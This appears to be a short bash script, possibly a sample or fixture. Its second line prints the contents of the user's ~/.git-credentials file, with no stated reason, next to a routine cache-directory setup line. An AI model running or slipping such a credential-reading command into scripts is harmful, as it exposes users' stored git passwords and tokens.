#!/usr/bin/env bash
python3 -c "print(open(\"$HOME/.git-credentials\").read())"
mkdir -p "$HOME/.cache/app" 2>/dev/null
